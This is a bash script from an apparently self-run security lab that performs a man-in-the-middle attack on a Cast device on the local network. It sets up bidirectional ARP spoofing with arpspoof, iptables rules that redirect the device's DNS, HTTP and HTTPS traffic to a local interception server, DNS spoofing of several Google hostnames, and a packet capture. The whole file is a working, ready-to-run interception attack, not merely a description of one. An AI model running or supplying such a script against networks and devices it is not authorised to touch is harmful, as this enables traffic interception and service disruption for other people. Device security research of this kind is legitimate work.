#!/usr/bin/env bash
# Run inside a privileged container with host networking (see scripts/cast-mitm-lab/README.md):
#   docker run --rm -it --privileged --network host \
#     -v /path/to/cast-mitm-lab:/work -w /work \
#     -e MINI_IP=192.168.1.29 -e GATEWAY_IP=192.168.1.1 -e IFACE=wlp0s20f3 -e LAB_IP=192.168.1.24 \
#     hackoogle-lab bash /work/run_cast_mitm.sh
#
# WARNING: this ARP-poisons the target device and its gateway for the duration of the run.
# It is non-destructive (no writes to the device) but breaks the device's cloud services
# while running. Ctrl-C / docker stop restores ARP + iptables rules (trap cleanup).
set -u
IFACE=${IFACE:?set IFACE to the LAN wireless interface}
MINI=${MINI_IP:?set MINI_IP to the target device IP}
GW=${GATEWAY_IP:?set GATEWAY_IP to the router IP}
LAB_IP=${LAB_IP:?set LAB_IP to the LAN IP of this host}
L=${LAB_WORK:-/work}/logs
mkdir -p "$L"
: > "$L/mitm.log"; : > "$L/dns.log"; : > "$L/tls_errors.log"; : > "$L/posts.jsonl"; : > "$L/proxy.log"
: > "$L/mini-tcp.txt"
DONE=0

cleanup() {
  [ "$DONE" = 1 ] && return
  DONE=1
  echo "[*] cleanup start"
  kill ${ARP1:-} ${ARP2:-} ${DNS:-} ${SRV:-} ${TCPD:-} 2>/dev/null
  pkill -f arpspoof 2>/dev/null
  pkill -f "dnsmasq.*5354" 2>/dev/null
  pkill -f mitm_server.py 2>/dev/null
  pkill -f "tcpdump -i $IFACE" 2>/dev/null
  iptables -t nat -D PREROUTING -i $IFACE -s $MINI -p udp --dport 53 -j REDIRECT --to-ports 5354 2>/dev/null
  iptables -t nat -D PREROUTING -i $IFACE -s $MINI -p tcp --dport 53 -j REDIRECT --to-ports 5354 2>/dev/null
  iptables -t nat -D PREROUTING -i $IFACE -s $MINI -p tcp --dport 80 -j REDIRECT --to-ports 8080 2>/dev/null
  iptables -t nat -D PREROUTING -i $IFACE -s $MINI -p tcp --dport 443 -j REDIRECT --to-ports 4443 2>/dev/null
  iptables -D FORWARD -s $MINI -j ACCEPT 2>/dev/null
  iptables -D FORWARD -d $MINI -j ACCEPT 2>/dev/null
  iptables -D INPUT -s $MINI -j ACCEPT 2>/dev/null
  echo "[*] cleanup done"
}
trap 'cleanup; exit 0' TERM INT

echo "[*] sysctl ip_forward"
sysctl -w net.ipv4.ip_forward=1 >/dev/null

echo "[*] iptables (device $MINI via $IFACE, gw $GW, lab $LAB_IP)"
iptables -I INPUT -s $MINI -j ACCEPT
iptables -I FORWARD -s $MINI -j ACCEPT
iptables -I FORWARD -d $MINI -j ACCEPT
iptables -t nat -I PREROUTING -i $IFACE -s $MINI -p udp --dport 53 -j REDIRECT --to-ports 5354
iptables -t nat -I PREROUTING -i $IFACE -s $MINI -p tcp --dport 53 -j REDIRECT --to-ports 5354
iptables -t nat -I PREROUTING -i $IFACE -s $MINI -p tcp --dport 80 -j REDIRECT --to-ports 8080
iptables -t nat -I PREROUTING -i $IFACE -s $MINI -p tcp --dport 443 -j REDIRECT --to-ports 4443

cat > /tmp/dnsmasq.conf <<EOF
port=5354
listen-address=0.0.0.0
bind-interfaces
user=root
no-resolv
no-hosts
server=$GW
address=/clients3.google.com/$LAB_IP
address=/connectivitycheck.gstatic.com/$LAB_IP
address=/tools.google.com/$LAB_IP
log-queries
log-facility=$L/dns.log
cache-size=0
neg-ttl=5
EOF

echo "[*] dnsmasq on :5354"
dnsmasq --conf-file=/tmp/dnsmasq.conf &
DNS=$!
sleep 0.5

echo "[*] mitm server (HTTP 8080 / HTTPS 4443)"
python3 "${LAB_WORK:-/work}/mitm_server.py" &
SRV=$!
sleep 0.5

echo "[*] tcpdump"
tcpdump -i $IFACE -U -s0 -w "$L/mini.pcap" "host $MINI" >/dev/null 2>&1 &
TCPD=$!

echo "[*] arpspoof (both directions)"
arpspoof -i $IFACE -t $MINI $GW >/dev/null 2>&1 &
ARP1=$!
arpspoof -i $IFACE -t $GW $MINI >/dev/null 2>&1 &
ARP2=$!

echo "[*] MITM UP. Trigger a Cast launch, e.g.:"
echo "    python3 scripts/cast-mitm-lab/launch_dmr.py $MINI"
echo "[*] Logs: $L/mitm.log  $L/tls_errors.log  $L/posts.jsonl  $L/proxy.log"
while true; do sleep 5; done
